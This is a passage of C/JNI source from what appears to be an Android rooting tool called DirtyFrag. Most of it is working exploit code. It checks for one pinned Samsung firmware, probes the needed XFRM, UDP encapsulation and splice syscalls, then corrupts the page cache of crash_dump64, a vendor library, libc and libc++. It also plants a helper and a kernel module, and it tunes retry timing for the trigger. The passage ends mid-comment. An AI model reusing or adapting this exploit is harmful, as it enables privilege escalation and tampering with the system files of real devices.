    dfr_add_span(&g_gate.prov_ns, t0, dfr_now_ns());
    return rc;
}

/*
 * Gate A (target detection) + Gate B (kernel/userspace validation).
 * Returns:
 *   0  -> proceed (exact ZZIC validated, or an unrelated upstream device)
 *  -1  -> refuse (ZZIC mismatch, or a ZZIC identity that fails validation)
 * FAIL-CLOSED: on the ZZIC target every Gate B boundary must PASS or the whole
 * chain aborts before a single page-cache write happens.
 */
static int gate_target(struct Reporter *reporter, dfr_target_class *out_cls,
                       int artefacts) {
    char manufacturer[128], model[128], device[128], display[192], fingerprint[256];
    char abi[64], sdkstr[32], relstr[32];
    if (out_cls) *out_cls = DFR_TARGET_UPSTREAM_GENERIC;
    /* Reset here, not at the call site: this is the only entry point, and a
     * reset the caller owns is a reset a new caller forgets. */
    memset(&g_gate, 0, sizeof(g_gate));
    const unsigned long long t_prop = dfr_now_ns();
    prop_get("ro.product.manufacturer", manufacturer, sizeof(manufacturer), "");
    prop_get("ro.product.model", model, sizeof(model), "");
    prop_get("ro.product.device", device, sizeof(device), "");
    prop_get("ro.build.display.id", display, sizeof(display), "");
    prop_get("ro.build.fingerprint", fingerprint, sizeof(fingerprint), "");
    prop_get("ro.product.cpu.abi", abi, sizeof(abi), "");
    prop_get("ro.build.version.sdk", sdkstr, sizeof(sdkstr), "0");
    prop_get("ro.build.version.release", relstr, sizeof(relstr), "0");

    dfr_add_span(&g_gate.prop_ns, t_prop, dfr_now_ns());

    struct utsname u;
    memset(&u, 0, sizeof(u));
    uname(&u);
    long page_size = sysconf(_SC_PAGESIZE);

    struct ObservedTarget obs = {
        .manufacturer = manufacturer, .model = model, .device = device,
        .sdk = atoi(sdkstr), .android_release = atoi(relstr),
        .display = display, .fingerprint = fingerprint,
        .kernel_release = u.release, .kernel_version = u.version,
        .kernel_arch = u.machine, .page_size = page_size, .abi = abi,
    };

    REPORTLN("[DFR][TARGET] ENTER");
    REPORTLN("[DFR][TARGET] TARGET_MANUFACTURER=%s", manufacturer);
    REPORTLN("[DFR][TARGET] TARGET_MODEL=%s", model);
    REPORTLN("[DFR][TARGET] TARGET_DEVICE=%s", device);
    REPORTLN("[DFR][TARGET] TARGET_DISPLAY=%s", display);
    REPORTLN("[DFR][TARGET] TARGET_FINGERPRINT=%s", fingerprint);
    REPORTLN("[DFR][TARGET] TARGET_SDK=%d", obs.sdk);
    REPORTLN("[DFR][TARGET] TARGET_ANDROID_RELEASE=%d", obs.android_release);
    REPORTLN("[DFR][TARGET] TARGET_KERNEL_RELEASE=%s", u.release);
    REPORTLN("[DFR][TARGET] TARGET_KERNEL_VERSION=%s", u.version);
    REPORTLN("[DFR][TARGET] TARGET_PAGE_SIZE=%ld", page_size);
    REPORTLN("[DFR][TARGET] TARGET_ABI=%s", abi);

    struct TargetMatch m;
    dfr_target_class cls = dfr_classify_target(&obs, &m);
    const struct TargetProfile *p = dfr_profile_for_class(cls);
    if (out_cls) *out_cls = cls;

    if (cls == DFR_TARGET_UPSTREAM_GENERIC) {
        REPORTLN("[DFR][TARGET] TARGET_PROFILE=UPSTREAM_GENERIC");
        REPORTLN("[DFR][TARGET] PASS (unrelated device; upstream generic path)");
        return 0;
    }

    if (p == NULL && cls == DFR_TARGET_MISMATCH) {
        if (strstr(display, "DZIF") || strstr(fingerprint, "DZIF") ||
            strstr(u.release, "DZIF"))
            p = &DFR_PROFILE_DZIF;
        else
            p = &DFR_PROFILE_ZZIC;
    }
    if (p == NULL) {
        REPORTLN("[DFR][TARGET] FAIL internal profile selection returned NULL");
        return -1;
    }

    if (!m.manufacturer_ok) REPORTLN("[DFR][TARGET] MISMATCH manufacturer: got=%s want=%s", manufacturer, p->manufacturer);
    if (!m.model_ok)        REPORTLN("[DFR][TARGET] MISMATCH model: got=%s want=%s", model, p->model);
    if (!m.device_ok)       REPORTLN("[DFR][TARGET] MISMATCH device: got=%s want=%s", device, p->device);
    if (!m.sdk_ok)          REPORTLN("[DFR][TARGET] MISMATCH sdk: got=%d want=%d", obs.sdk, p->sdk);
    if (!m.android_release_ok) REPORTLN("[DFR][TARGET] MISMATCH android_release: got=%d want=%d", obs.android_release, p->android_release);
    if (!m.display_ok)      REPORTLN("[DFR][TARGET] MISMATCH display: got=%s want=%s", display, p->display);
    if (!m.fingerprint_ok)  REPORTLN("[DFR][TARGET] MISMATCH fingerprint: got=%s want=%s", fingerprint, p->fingerprint);
    if (!m.kernel_release_ok) REPORTLN("[DFR][TARGET] MISMATCH kernel_release: got=%s want=%s", u.release, p->kernel_release);
    if (!m.kernel_version_ok) REPORTLN("[DFR][TARGET] MISMATCH kernel_version: got=%s want=%s", u.version, p->kernel_version);
    if (!m.kernel_arch_ok)  REPORTLN("[DFR][TARGET] MISMATCH kernel_arch: got=%s want=%s", u.machine, p->kernel_arch);
    if (!m.page_size_ok)    REPORTLN("[DFR][TARGET] MISMATCH page_size: got=%ld want=%ld", page_size, p->page_size);
    if (!m.abi_ok)          REPORTLN("[DFR][TARGET] MISMATCH abi: got=%s want=%s", abi, p->abi);

    if (cls == DFR_TARGET_MISMATCH) {
        REPORTLN("[DFR][TARGET] TARGET_PROFILE=MISMATCH");
        REPORTLN("[DFR][TARGET] FAIL fail-closed: device asserts the SM-S938B/pa3q"
                 " anchor but matches no pinned exact firmware. Refusing.");
        return -1;
    }

    REPORTLN("[DFR][TARGET] TARGET_PROFILE=%s", p->id);
    REPORTLN("[DFR][TARGET] PASS exact identity");

    int rc = 0;
    REPORTLN("[DFR][KERNEL] ENTER");
    if (dfr_streq(u.release, p->kernel_release))
        REPORTLN("[DFR][KERNEL] EXACT_KERNEL_IDENTITY=PASS profile=%s", p->id);
    else { REPORTLN("[DFR][KERNEL] EXACT_KERNEL_IDENTITY=FAIL got=%s want=%s", u.release, p->kernel_release); rc = -1; }

    if (dfr_streq(u.version, p->kernel_version))
        REPORTLN("[DFR][KERNEL] EXACT_KERNEL_VERSION=PASS profile=%s", p->id);
    else { REPORTLN("[DFR][KERNEL] EXACT_KERNEL_VERSION=FAIL got=%s want=%s", u.version, p->kernel_version); rc = -1; }

    if (dfr_streq(u.machine, p->kernel_arch))
        REPORTLN("[DFR][KERNEL] EXACT_KERNEL_ARCH=PASS (%s)", u.machine);
    else { REPORTLN("[DFR][KERNEL] EXACT_KERNEL_ARCH=FAIL got=%s want=%s", u.machine, p->kernel_arch); rc = -1; }

    if (page_size == p->page_size)
        REPORTLN("[DFR][KERNEL] EXACT_PAGE_SIZE=PASS (%ld)", page_size);
    else { REPORTLN("[DFR][KERNEL] EXACT_PAGE_SIZE=FAIL got=%ld want=%ld", page_size, p->page_size); rc = -1; }

    REPORTLN("[DFR][USERSPACE] ENTER");
    char libc_real[512];
    ssize_t ll = readlink("/system/lib64/libc.so", libc_real, sizeof(libc_real) - 1);
    if (ll > 0) {
        libc_real[ll] = 0;
        REPORTLN("[DFR][USERSPACE] LIBC_SYMLINK=%s", libc_real);
    } else {
        REPORTLN("[DFR][USERSPACE] LIBC_SYMLINK not a symlink (errno=%d) - validating in place", errno);
    }

    if (artefacts & DFR_ART_CRASHDUMP) {
        if (gate_hash(reporter, "EXACT_CRASHDUMP_IDENTITY", kCrashDump, p->crashdump_sha256, 1)) rc = -1;
    } else {
        REPORTLN("[DFR][USERSPACE] EXACT_CRASHDUMP_IDENTITY SKIP (not this stage's artefact)");
    }
    if (artefacts & DFR_ART_VENDOR) {
        if (gate_vendor_provenance(reporter, cls, p)) rc = -1;
    } else {
        REPORTLN("[DFR][USERSPACE] EXACT_VENDOR_PROVENANCE SKIP (not this stage's artefact)");
    }
    if (artefacts & DFR_ART_LIBC) {
        if (gate_hash(reporter, "EXACT_LIBC_IDENTITY", "/system/lib64/libc.so", p->libc_sha256, 1)) rc = -1;
    } else {
        REPORTLN("[DFR][USERSPACE] EXACT_LIBC_IDENTITY SKIP (not this stage's artefact)");
    }
    if (artefacts & DFR_ART_LIBCXX) {
        if (gate_hash(reporter, "EXACT_LIBCXX_IDENTITY", "/system/lib64/libc++.so", p->libcxx_sha256, 1)) rc = -1;
    } else {
        REPORTLN("[DFR][USERSPACE] EXACT_LIBCXX_IDENTITY SKIP (not this stage's artefact)");
    }

    if (rc == 0) {
        REPORTLN("[DFR][KERNEL] PASS");
        REPORTLN("[DFR][USERSPACE] PASS");
        REPORTLN("[DFR][TARGET] gate A/B complete: proceeding on validated %s target", p->id);
    } else {
        REPORTLN("[DFR][TARGET] FAIL fail-closed: exact %s identity but a kernel/userspace"
                 " boundary did not validate. Refusing before any patch.", p->id);
    }
    return rc;
}

/*
 * Gate G, evaluated identically by every stage that writes to the page cache.
 * The decision itself lives in target_profile.c so the host tests exercise the
 * same logic the device runs; this wrapper only logs the boundary.
 */
/*
 * One stage's gate cost, one number per line.
 *
 * Short tags and one value per line because DfrRootCoordinator.profileLabel
 * truncates each mark at 28 characters: a single rich line lost every
 * WRITECOST number once already, and boot f8c1bb89 came back with
 * `[DFR][WRITECOST]_n=208_helpe` and nothing else.
 *
 * `gt` is the whole gate_target call, so gt - (pr + gh + gp) is what the
 * comparisons themselves cost once the reads are accounted for. `gm` is the
 * module policy, which runs in all three stages (AGENTS.md 3.2) and reads
 * nothing from disk, so a large value there would be a surprise worth having.
 */
static void report_gate_cost(struct Reporter *reporter, const char *tag,
                             unsigned long long target_ns,
                             unsigned long long policy_ns) {
    REPORTLN("%s gt_us=%llu", tag, target_ns / 1000);
    REPORTLN("%s pr_us=%llu", tag, g_gate.prop_ns / 1000);
    REPORTLN("%s gh_us=%llu", tag, g_gate.hash_ns / 1000);
    REPORTLN("%s gp_us=%llu", tag, g_gate.prov_ns / 1000);
    REPORTLN("%s gm_us=%llu", tag, policy_ns / 1000);
}

static int gate_module_policy(struct Reporter *reporter, dfr_target_class cls) {
    const struct TargetProfile *p = dfr_profile_for_class(cls);
    dfr_module_policy v = dfr_module_policy_eval(cls, p);
    if (v == DFR_MODULE_POLICY_NOT_APPLICABLE)
        return 0;

    const char *id = p ? p->id : "<missing-profile>";
    REPORTLN("[DFR][MODULE] ENTER");
    REPORTLN("[DFR][MODULE] EXACT_MODULE_POLICY=%s profile=%s",
             dfr_module_policy_name(v), id);
    switch (v) {
        case DFR_MODULE_POLICY_ALLOW:
            return 0;
        case DFR_MODULE_POLICY_REFUSE_UNVERIFIED:
            REPORTLN("[DFR][MODULE] EXACT_MODULE=UNVERIFIED profile=%s", id);
            break;
        case DFR_MODULE_POLICY_REFUSE_NO_DIGEST:
            REPORTLN("[DFR][MODULE] ko_verified=1 but no ko_sha256 is pinned");
            break;
        case DFR_MODULE_POLICY_REFUSE_NO_FILENAME:
            REPORTLN("[DFR][MODULE] ko_verified=1 but ko_filename is not set");
            break;
        default:
            REPORTLN("[DFR][MODULE] unrecognised policy verdict; refusing");
            break;
    }
    REPORTLN("[DFR][MODULE] FAIL fail-closed: no page-cache write on %s while Gate G is unproven", id);
    return -1;
}

int patch_ko(struct Reporter *reporter) {
    /* Which stage these gate numbers belong to. */
    static const char *const GATE_TAG = "GK";

    /*
     * Fail-closed Gate A/B chokepoint: no page-cache corruption runs until the
     * exact ZZIC target is validated (or the device is proven unrelated and
     * takes the upstream generic path). A partial ZZIC match aborts here.
     */
    dfr_target_class cls = DFR_TARGET_UPSTREAM_GENERIC;
    /* patch_ko() writes BOTH crash_dump64 (patch #1) and the vendor file
     * (patch #2), so it owns both artefact boundaries. */
    const unsigned long long t_gt = dfr_now_ns();
    int gt_rc = gate_target(reporter, &cls, DFR_ART_CRASHDUMP | DFR_ART_VENDOR);
    unsigned long long gt_ns = 0;
    dfr_add_span(&gt_ns, t_gt, dfr_now_ns());
    if (gt_rc != 0) {
        REPORTLN("[DFR][TARGET] aborting: target gate refused");
        return 1;
    }

    /*
     * Module selection and the Gate-G module policy are resolved BEFORE the
     * first write: both are pure lookups, and a refusal here must not leave
     * crash_dump64 already corrupted in the page cache.
     */
    int android_release = 0;
    int kver_major = 0;
    int kver_minor = 0;
    if (read_device_versions(&android_release, &kver_major, &kver_minor) != 0) {
        REPORTLN("unsupported device: version check failed");
        LOGE("version check failed");
        return 1;
    }
    const struct KoImage *ko = select_ko_image(android_release, kver_major, kver_minor);
    if (ko == NULL) {
        REPORTLN("unsupported kernel %d.%d android %d", kver_major, kver_minor, android_release);
        LOGE("unsupported kernel %d.%d android %d", kver_major, kver_minor, android_release);
        return 1;
    }
    REPORTLN("* ko android%d-%d.%d (%d bytes)", ko->android_release, ko->kver_major, ko->kver_minor, (int)(ko->end - ko->start));

    /*
     * Fail-closed module policy, shared with patch_libc()/patch_cxx() so the
     * refusal is identical at every page-cache entry point: on the exact ZZIC
     * target the generic android15-6.6 image remains UNVERIFIED, and missing
     * evidence is never an execution override.
     */
    const unsigned long long t_gm = dfr_now_ns();
    int gm_rc = gate_module_policy(reporter, cls);
    unsigned long long gm_ns = 0;
    dfr_add_span(&gm_ns, t_gm, dfr_now_ns());
    report_gate_cost(reporter, GATE_TAG, gt_ns, gm_ns);
    if (gm_rc != 0)
        return 1;

    if (dfr_target_is_exact(cls)) {
        const struct TargetProfile *p = dfr_profile_for_class(cls);
        if (p == NULL) {
            REPORTLN("[DFR][MODULE] FAIL exact class has no profile");
            return 1;
        }

        if (cls == DFR_TARGET_S25U_ZZIC) {
            ko = &ko_image_zzic;
        } else if (cls == DFR_TARGET_S25U_DZIF ||
                   cls == DFR_TARGET_S25U_DZIF_OWO) {
            /*
             * Both One UI 9 profiles name one kernel image, so they select
             * one module. The OWO device's live BTF digest equals the one
             * the DZIF witness table was derived from, which is what makes
             * this a shared artefact rather than a reused name; see
             * DFR_PROFILE_DZIF_OWO. The guard stays on the same macro, so
             * a demotion refuses both.
             */
#if DFR_DZIF_KO_VERIFIED
            ko = &ko_image_dzif;
#else
            REPORTLN("[DFR][MODULE] FAIL DZIF module tuple is not promoted");
            return 1;
#endif
        } else {
            REPORTLN("[DFR][MODULE] FAIL unrecognised exact target class");
            return 1;
        }

        REPORTLN("[DFR][MODULE] EXACT_MODULE_SELECTED=PASS profile=%s (%d bytes)",
                 p->id, (int)(ko->end - ko->start));

        const char *want = p->ko_sha256;
        dfr_sha256_ctx sc;
        uint8_t digest[32];
        char hex[65];
        dfr_sha256_init(&sc);
        dfr_sha256_update(&sc, ko->start, (size_t)(ko->end - ko->start));
        dfr_sha256_final(&sc, digest);
        dfr_sha256_hex(digest, hex);

        REPORTLN("[DFR][MODULE] ko_filename=%s",
                 p->ko_filename ? p->ko_filename : "<unnamed>");
        REPORTLN("[DFR][MODULE] ko_sha256_actual=%s", hex);
        if (want == NULL || strcmp(hex, want) != 0) {
            REPORTLN("[DFR][MODULE] FAIL module digest does not match profile=%s", p->id);
            REPORTLN("[DFR][MODULE] expected=%s", want ? want : "<unpinned>");
            return 1;
        }
        REPORTLN("[DFR][MODULE] EXACT_MODULE_BINDING=PASS profile=%s", p->id);
    }

    //char buf[] = {1,2,3,4};
    LOGD("patch1");
    size_t len = splice_helper_end - splice_helper_start;
    // "/vendor/lib/libstagefright_soft_g711dec.so"
    LOGD("patching crashdump");
    REPORTLN("* patch #1");
    int ret =
    patch_file(kCrashDump, splice_helper_start, len, 0, 0xdead0000, 0, reporter);

    LOGD("patch crashdump ret %d", ret);
    if (ret) {
        REPORTLN("patch #1 ret %d", ret);
        return ret;
    }

    len = ko->end - ko->start;

    LOGD("patching vendorfile");
    REPORTLN("* patching #2");
    ret = patch_file("[vendorfile]", (char *)ko->start, len, 0, 0xdead0000, 1, reporter);
        // patch_file("", buf, sizeof(buf), 0, 0xdead0000, 1);

    LOGD("patch2 ret %d", ret);
    if (ret) {
        REPORTLN("patch #2 ret %d", ret);
    }

    return ret;
}

JNIEXPORT jint JNICALL
Java_org_lsposed_lspromise_DirtyFrag_patchMod(JNIEnv *env, jclass clazz) {
    LOGI("starting patchMod uid=%d", getuid());
    /*
    int fd = open(kCrashDump, O_RDONLY);
    LOGD("leaked crashdump32 fd %d", fd);
    struct stat st;
    fstat(fd, &st);
    LOGD("mmap sz %zu", st.st_size);
    void *addr = mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
    LOGD("mmap addr %p", addr);*/

    pid_t cpid = fork();
    if (cpid < 0) return 1;

    if (cpid == 0) {
        int rc = patch_ko(NULL);
        _exit(rc == 0 ? 0 : 2);
    }
    int cstatus;
    waitpid(cpid, &cstatus, 0);
    if (!WIFEXITED(cstatus) || WEXITSTATUS(cstatus) != 0) {
        LOGE("corruption stage failed (status=0x%x)", cstatus);
        return 1;
    }

    LOGI("page-cache patched");
    return 0;
}

JNIEXPORT jint JNICALL
Java_org_lsposed_lspromise_DirtyFrag_patchLibc(JNIEnv *env, jclass clazz) {
    LOGI("starting patchLibc uid=%d", getuid());
    pid_t cpid = fork();
    if (cpid < 0) return 1;
    if (cpid == 0) {
        int rc = patch_libc(NULL);
        _exit(rc == 0 ? 0 : 2);
    }
    int cstatus;
    waitpid(cpid, &cstatus, 0);
    if (!WIFEXITED(cstatus) || WEXITSTATUS(cstatus) != 0) {
        LOGE("corruption stage failed (status=0x%x)", cstatus);
        return 1;
    }

    LOGI("page-cache patched");
    return 0;
}

JNIEXPORT jint JNICALL
Java_org_lsposed_lspromise_DirtyFrag_patchCxx(JNIEnv *env, jclass clazz) {
    LOGI("starting patchCxx uid=%d", getuid());
    pid_t cpid = fork();
    if (cpid < 0) return 1;
    if (cpid == 0) {
        int rc = patch_cxx(0, NULL);
        _exit(rc == 0 ? 0 : 2);
    }
    int cstatus;
    waitpid(cpid, &cstatus, 0);
    if (!WIFEXITED(cstatus) || WEXITSTATUS(cstatus) != 0) {
        LOGE("corruption stage failed (status=0x%x)", cstatus);
        return 1;
    }

    LOGI("page-cache patched");
    return 0;
}


/*
 * Non-destructive remote preflight.
 *
 * This runs inside com.android.networkstack.process immediately before the
 * point-of-no-return transaction. It exercises only the syscall families and
 * per-socket setup the DirtyFrag path needs. It deliberately does NOT send
 * XFRM_MSG_NEWSA/DELSA, touch a target file, execute crash_dump64, load a
 * module, alter SELinux state, or create any /dev/df marker.
 *
 * Return 0 only when every probe succeeds. The bitmask is diagnostic only; the
 * coordinator treats every non-zero result as a hard refusal before runAll().
 */
static int dfr_remote_preflight(struct Reporter *reporter) {
    unsigned failures = 0;

    /* NETLINK_XFRM socket + bind: exercises socket()/bind() under seccomp. */
    errno = 0;
    int xfrm = socket(AF_NETLINK, SOCK_RAW | SOCK_CLOEXEC, NETLINK_XFRM);
    if (xfrm < 0) {
        failures |= 1u << 0;
        REPORTLN("[DFR][PREFLIGHT] NETLINK_XFRM=FAIL errno=%d (%s)",
                 errno, strerror(errno));
    } else {
        struct sockaddr_nl nl;
        memset(&nl, 0, sizeof(nl));
        nl.nl_family = AF_NETLINK;
        errno = 0;
        if (bind(xfrm, (struct sockaddr *)&nl, sizeof(nl)) != 0) {
            failures |= 1u << 0;
            REPORTLN("[DFR][PREFLIGHT] NETLINK_XFRM_BIND=FAIL errno=%d (%s)",
                     errno, strerror(errno));
        } else {
            REPORTLN("[DFR][PREFLIGHT] NETLINK_XFRM=PASS");
        }
        close(xfrm);
    }

    /*
     * UDP encapsulation option used by the exploit. The socket is ephemeral and
     * never sends a datagram, so this tests policy/capability without affecting
     * another socket or the XFRM state table.
     */
    errno = 0;
    int udp = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
    if (udp < 0) {
        failures |= 1u << 1;
        REPORTLN("[DFR][PREFLIGHT] UDP_SOCKET=FAIL errno=%d (%s)",
                 errno, strerror(errno));
    } else {
        struct sockaddr_in sa;
        memset(&sa, 0, sizeof(sa));
        sa.sin_family = AF_INET;
        sa.sin_port = 0;
        sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        int encap = UDP_ENCAP_ESPINUDP;
        errno = 0;
        if (bind(udp, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
            failures |= 1u << 1;
            REPORTLN("[DFR][PREFLIGHT] UDP_BIND=FAIL errno=%d (%s)",
                     errno, strerror(errno));
        } else if (setsockopt(udp, IPPROTO_UDP, UDP_ENCAP,
                              &encap, sizeof(encap)) != 0) {
            failures |= 1u << 1;
            REPORTLN("[DFR][PREFLIGHT] UDP_ENCAP=FAIL errno=%d (%s)",
                     errno, strerror(errno));
        } else {
            REPORTLN("[DFR][PREFLIGHT] UDP_ENCAP=PASS");
        }
        close(udp);
    }

    /*
     * mmap + pipe + vmsplice + splice, but the only sink is /dev/null. This
     * exercises the exact zero-copy syscall family without involving any
     * page-cache target.
     */
    long ps = sysconf(_SC_PAGESIZE);
    if (ps <= 0) ps = 4096;
    errno = 0;
    void *page = mmap(NULL, (size_t)ps, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (page == MAP_FAILED) {
        failures |= 1u << 2;
        REPORTLN("[DFR][PREFLIGHT] MMAP=FAIL errno=%d (%s)",
                 errno, strerror(errno));
    } else {
        ((unsigned char *)page)[0] = 0x5a;
        int pfd[2] = {-1, -1};
        int nullfd = -1;
        errno = 0;
        if (pipe(pfd) != 0) {
            failures |= 1u << 2;
            REPORTLN("[DFR][PREFLIGHT] PIPE=FAIL errno=%d (%s)",
                     errno, strerror(errno));
        } else {
            struct iovec iov = {.iov_base = page, .iov_len = 1};
            errno = 0;
            ssize_t n = vmsplice(pfd[1], &iov, 1, 0);
            if (n != 1) {
                failures |= 1u << 2;
                REPORTLN("[DFR][PREFLIGHT] VMSPLICE=FAIL rc=%zd errno=%d (%s)",
                         n, errno, strerror(errno));
            } else {
                errno = 0;
                nullfd = open("/dev/null", O_WRONLY | O_CLOEXEC);
                if (nullfd < 0) {
                    failures |= 1u << 2;
                    REPORTLN("[DFR][PREFLIGHT] DEVNULL=FAIL errno=%d (%s)",
                             errno, strerror(errno));
                } else {
                    errno = 0;
                    n = splice(pfd[0], NULL, nullfd, NULL, 1, 0);
                    if (n != 1) {
                        failures |= 1u << 2;
                        REPORTLN("[DFR][PREFLIGHT] SPLICE=FAIL rc=%zd errno=%d (%s)",
                                 n, errno, strerror(errno));
                    } else {
                        REPORTLN("[DFR][PREFLIGHT] MMAP_PIPE_VMSPLICE_SPLICE=PASS");
                    }
                }
            }
        }
        if (nullfd >= 0) close(nullfd);
        if (pfd[0] >= 0) close(pfd[0]);
        if (pfd[1] >= 0) close(pfd[1]);
        munmap(page, (size_t)ps);
    }

    /*
     * Process creation/wait, with an immediate _exit child and no exec. This is
     * sufficient to expose a seccomp denial of the process-creation syscall
     * family while keeping the preflight free of helper execution.
     */
    errno = 0;
    pid_t child = fork();
    if (child < 0) {
        failures |= 1u << 3;
        REPORTLN("[DFR][PREFLIGHT] FORK=FAIL errno=%d (%s)",
                 errno, strerror(errno));
    } else if (child == 0) {
        _exit(0);
    } else {
        int status = 0;
        errno = 0;
        if (TEMP_FAILURE_RETRY(waitpid(child, &status, 0)) < 0 ||
            !WIFEXITED(status) || WEXITSTATUS(status) != 0) {
            failures |= 1u << 3;
            REPORTLN("[DFR][PREFLIGHT] FORK_WAIT=FAIL status=0x%x errno=%d (%s)",
                     status, errno, strerror(errno));
        } else {
            REPORTLN("[DFR][PREFLIGHT] FORK_WAIT=PASS");
        }
    }

    if (failures == 0) {
        REPORTLN("[DFR][PREFLIGHT] PASS all non-destructive syscall probes");
        return 0;
    }

    REPORTLN("[DFR][PREFLIGHT] FAIL mask=0x%x; refusing before runAll", failures);
    return (int)failures;
}

JNIEXPORT jint JNICALL
Java_org_lsposed_lspromise_DirtyFrag_preflight(JNIEnv *env, jobject thiz) {
    struct Reporter reporterobj = {
        .env = env,
        .obj = thiz
    };
    return dfr_remote_preflight(&reporterobj);
}

static int createOrphanProcess() {

    int pid = fork();
    if (pid < 0) {
        PLOGE("fork");
    } else if (pid == 0) {
        int pid2 = fork();
        if (pid2 < 0) {
            PLOGE("fork2");
        } else if (pid2 == 0) {
            sleep(1);
            _exit(0);
        } else {
            LOGD("created orphan process %d", pid2);
            _exit(0);
        }
    } else {
        TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    }
    return 0;
}

JNIEXPORT jint JNICALL
Java_org_lsposed_lspromise_DirtyFrag_createOrphanProcess(JNIEnv *env, jclass clazz) {
    return createOrphanProcess();
}

/*
 * Marker probe. access() failing for a reason other than ENOENT (an SELinux
 * denial on /dev, most likely) means the marker's state could not be determined,
 * which is a different fact from "the marker is present" - signals are never
 * collapsed (dossier section 46). errno is cleared first so a stale value left
 * by an earlier call can never decide the verdict.
 *
 * Returns 1 present, 0 absent, -1 undeterminable.
 */
static int probe_marker(const char *path) {
    errno = 0;
    if (access(path, F_OK) == 0) return 1;
    if (errno == ENOENT) return 0;
    return -1;
}
static int has_mutex(void) {
    return probe_marker("/dev/df");
}
static int has_mark(int num) {
    char buf[32];
    snprintf(buf, sizeof(buf), "/dev/dfm%d", num);
    return probe_marker(buf);
}

JNIEXPORT jint JNICALL
Java_org_lsposed_lspromise_DirtyFrag_runAll(JNIEnv *env, jobject thiz) {
    struct Reporter reporterobj = {
        .env = env,
        .obj = thiz
    }, *reporter = &reporterobj;
    if (patch_ko(reporter)) {
        return 3;
    }
    if (patch_libc(reporter)) {
        return 3;
    }
    if (patch_cxx(0, reporter)) {
        return 3;
    }
    /*
     * Hoisted out of the loop so the FINAL verdict can report what was last
     * observed instead of a sentence that fits every failure.
     *
     * Initialised to -1 - undeterminable - because that is the honest value
     * before anything has been probed, and because `0` here would mean "absent",
     * which is a measurement nobody has taken yet (AGENTS.md 2).
     */
    int mark = -1, mark1 = -1, mark2 = -1, mark3 = -1, mark4 = -1;
    /*
     * A backoff that MEASURES the settle time instead of guessing it twice.
     *
     * The loop waits and re-triggers - `createOrphanProcess()` runs every FIRING
     * iteration; see the phase split below for why it stopped running on every
     * iteration - so "it worked on the second try" has two possible causes with
     * two opposite fixes: the kernel needed more TIME, or it needed a SECOND
     * TRIGGER. A flat 500 ms answers neither, and a flat 30 ms would fix one
     * case and break the other.
     *
     * Boot d401cfd1 made this the question that matters. After the write path
     * was hoisted, patching fell from 4 035 ms to 856 ms and these sleeps became
     * 1 060 of 2 140 ms of native time - half the chain, and about the whole
     * remaining deficit against the boot animation.
     *
     * So the intervals grow, and whichever iteration succeeds reports the
     * cumulative settle it took. Succeeding at i=1 after 180 ms says the second
     * TRIGGER was what mattered; succeeding only once the cumulative time passes
     * ~500 ms, at whatever iteration, says it was the WAIT. The two readings
     * send the next change to different places, so they are kept apart
     * (AGENTS.md 3.7) rather than collapsed into "it took two tries".
     *
     * The tail is still 500 ms, four times over, so the per-iteration fallback
     * remains byte-for-byte the timing that has always worked on this device.
     *
     * RETRACTION, boot 66e4cb3c (2026-12-24). The paragraph above used to end
     * "the worst case is therefore slower to reach that timing by 460 ms, not a
     * shorter wait tried eight times". That is true per ITERATION and false for
     * the run: the flat 500 ms this replaced spent 1 000 ms on every one of the
     * eight, so the ramp cut the TOTAL settle budget from 8 000 ms to 4 920 ms -
     * a 38% reduction that the paragraph did not mention because the change was
     * argued one iteration at a time.
     *
     * The first degraded device to meet it exhausted the loop. That run hashed
     * five times slower than the cool-boot baseline (GK gh_us 55 061 against
     * 10 550) and never completed; the next boot, three times slower, succeeded
     * at i=4 after 1 920 ms of cumulative settle, where a cool boot takes i=0
     * and 60 ms. The ramp's head is worth keeping - it is free when it works -
     * and the budget it removed is not the head's to spend.
     *
     * So the budget is restored at the other end, and the loop stops conflating
     * two different jobs. Stage 1's FIRST action is
     * openat("/dev/df", O_CREAT|O_EXCL): once that file exists, no later stage 1
     * can run, so another createOrphanProcess() is provably a no-op and the only
     * thing that can still advance is the stage 2 already in flight. Boot
     * 66e4cb3c spent four of its eight attempts that way - fired, could not run,
     * and were counted as attempts.
     *
     * Firing and waiting are therefore separate phases. The ramp fires while the
     * mutex is unclaimed, bounded at 8 as it always was. Once it is claimed the
     * loop stops firing and polls the live stage 2 until the CUMULATIVE settle
     * reaches kBudgetUs, which is the 8 000 ms that predates 13d00c8. The
     * worst case is the budget this device always had; what changed is where it
     * is spent.
     *
     * Two things this does NOT claim. It does not claim 8 000 ms would have
     * saved 66e4cb3c: that stage 2 had about 4 s after dfm1 and did not advance,
     * so three more probably changes nothing. And the cool path is untouched -
     * i=0 at 60 ms still ends the whole loop, so the extra budget is paid only
     * by a run that was going to fail. What it does fix with certainty is a
     * mutex claimed LATE, which today ends the loop with zero grace for a stage 2
     * mid-flight, and a log that called four vacuous waits "attempts".
     */
    /*
     * The head was flattened on 2026-12-25, and boot 169b76dd is the reason.
     *
     * That run reported `TRIG ok i=3` and `TRIG ok t_ms=920`, which is exactly
     * the old ramp's cumulative settle through its fourth attempt
     * (2 * (30 + 60 + 120 + 250) ms, since every iteration sleeps settle_us
     * before firing AND after). So 920 ms of that boot's 1 630 ms native call
     * was the ramp's own waiting, not the kernel's work - the gates and all six
     * patches were done at 612 ms. The teardown exec'd 460 ms after the boot
     * animation had already gone, so the ramp's head is what cost that boot its
     * window.
     *
     * The new table is chosen so that no device can lose an attempt to it. At
     * every point in wall-clock time it has fired at least as many times as the
     * old one:
     *
     *     attempt i ended at (ms)   old:  60  180  420  920 1920 2920 3920 4920
     *                               new:  60  120  240  360  600 1100 2100 3100 4100 5100
     *
     * The degraded device this ramp was last tuned for succeeded at i=4 after
     * 1 920 ms; by that same 1 920 ms the new table is at i=6. Two extra
     * attempts, 180 ms more worst case, and a head that costs a boot in trouble
     * 560 ms less to reach its fourth try.
     *
     * The tail of four 500 000 entries is deliberately untouched: that is the
     * timing this device has always worked with, and the head is only allowed
     * to be fast in FRONT of it. Firing more often before the mutex is claimed
     * is provably cheap - stage 1's first action is
     * openat("/dev/df", O_CREAT|O_EXCL), so a second orphan either claims it
     * first or exits, and either way one stage 2 runs - which is the same
